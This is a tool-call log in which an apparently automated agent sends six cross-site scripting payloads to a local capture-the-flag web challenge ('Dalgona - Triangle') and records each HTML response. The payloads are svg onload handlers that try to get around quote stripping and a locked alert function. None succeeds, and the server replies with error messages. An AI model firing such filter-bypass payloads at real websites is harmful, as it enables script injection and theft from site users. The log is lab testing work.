# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-5
- **Identifier**: bypass_define_property_context
- **Call ID**: 3ETHfCqGTZKuG8AQ9Z6xuntv6bM

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32825
concurrent: 6
delay-seconds: 0
https: auto
keyword: XSS
max-body-size: 8192
method: GET
paths: |-
    /page?name=%22%3E%3Csvg/onload=window.__proto__.alert('XSS')%3E
    /page?name=%22%3E%3Csvg/onload=Object.getPrototypeOf(window).alert('XSS')%3E
    /page?name=%22%3E%3Csvg/onload=frames[0].alert('XSS')%3E
    /page?name=%22%3E%3Csvg/onload=self.alert.call(null,'XSS')%3E
    /page?name=%22%3E%3Csvg/onload=Function.prototype.constructor('alert(String.fromCharCode(88,83,83))')()%3E
    /page?name=%22%3E%3Csvg/onload=import('data:text/javascript,alert(%27XSS%27)')%3E
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 6
[info] Concurrency: 6, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [5/6] /page?name=%22%3E%3Csvg/onload=Function.prototype.constructor('alert(String.fromCharCode(88,83,83))')()%3E -> Status: 200, Size: 1085 bytes
[info] [1/6] /page?name=%22%3E%3Csvg/onload=window.__proto__.alert('XSS')%3E -> Status: 200, Size: 1037 bytes
[info] [6/6] /page?name=%22%3E%3Csvg/onload=import('data:text/javascript,alert(%27XSS%27)')%3E -> Status: 200, Size: 1051 bytes
[info] [4/6] /page?name=%22%3E%3Csvg/onload=self.alert.call(null,'XSS')%3E -> Status: 200, Size: 1035 bytes
[info] [3/6] /page?name=%22%3E%3Csvg/onload=frames[0].alert('XSS')%3E -> Status: 200, Size: 1030 bytes
[info] [2/6] /page?name=%22%3E%3Csvg/onload=Object.getPrototypeOf(window).alert('XSS')%3E -> Status: 200, Size: 950 bytes
[info] === Batch Request Summary ===
[info] Total: 6, Success: 6, Filtered: 0, Errors: 0
[info] Request #5: Found keyword 'XSS' in response
[info] Request #1: Found keyword 'XSS' in response
[info] Request #6: Found keyword 'XSS' in response
[info] Request #4: Found keyword 'XSS' in response
[info] Request #3: Found keyword 'XSS' in response
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-1302164058.txt
[info] === Batch HTTP Request Results ===
Total Requests: 6
Successful: 6
Filtered: 0
Errors: 0

--- Request #5 ---
Path: /page?name=%22%3E%3Csvg/onload=Function.prototype.constructor('alert(String.fromCharCode(88,83,83))')()%3E
Status: 200
Size: 1085 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:49:02 GMT
Content-Length: 1085


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="">vg/onload=Function.prototype.constructor('alert(String.fromCharCode(88,83,83))')()>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="">vg/onload=Function.prototype.constructor('alert(String.fromCharCode(88,83,83))')()>">
  24 |                 </form>
  25 |             </div>


--- Request #1 ---
Path: /page?name=%22%3E%3Csvg/onload=window.__proto__.alert('XSS')%3E
Status: 200
Size: 1037 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:49:02 GMT
Content-Length: 1037


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="">vg/onload=window.__proto__.alert()>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="">vg/onload=window.__proto__.alert()>">
  24 |                 </form>
  25 |             </div>


--- Request #6 ---
Path: /page?name=%22%3E%3Csvg/onload=import('data:text/javascript,alert(%27XSS%27)')%3E
Status: 200
Size: 1051 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:49:02 GMT
Content-Length: 1051


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="">vg/onload=import('data:text/javascript,alert()')>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="">vg/onload=import('data:text/javascript,alert()')>">
  24 |                 </form>
  25 |             </div>


--- Request #4 ---
Path: /page?name=%22%3E%3Csvg/onload=self.alert.call(null,'XSS')%3E
Status: 200
Size: 1035 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:49:04 GMT
Content-Length: 1035


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="">vg/onload=self.alert.call(null,)>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="">vg/onload=self.alert.call(null,)>">
  24 |                 </form>
  25 |             </div>


--- Request #3 ---
Path: /page?name=%22%3E%3Csvg/onload=frames[0].alert('XSS')%3E
Status: 200
Size: 1030 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:49:04 GMT
Content-Length: 1030


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="">vg/onload=frames[0].alert()>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="">vg/onload=frames[0].alert()>">
  24 |                 </form>
  25 |             </div>


--- Request #2 ---
Path: /page?name=%22%3E%3Csvg/onload=Object.getPrototypeOf(window).alert('XSS')%3E
Status: 200
Size: 950 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:49:05 GMT
Content-Length: 950


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="">vg/onload=Object.getPrototypeOf(window).alert()>">
                </form>
            </div>
        </div>
    </html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 5      /page?name=%22%3E%3Csvg/onload=Function.proto...   200      1085      
[info] 1      /page?name=%22%3E%3Csvg/onload=window.__proto...   200      1037      
[info] 6      /page?name=%22%3E%3Csvg/onload=import('data:t...   200      1051      
[info] 4      /page?name=%22%3E%3Csvg/onload=self.alert.cal...   200      1035      
[info] 3      /page?name=%22%3E%3Csvg/onload=frames[0].aler...   200      1030      
[info] 2      /page?name=%22%3E%3Csvg/onload=Object.getProt...   200      950       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
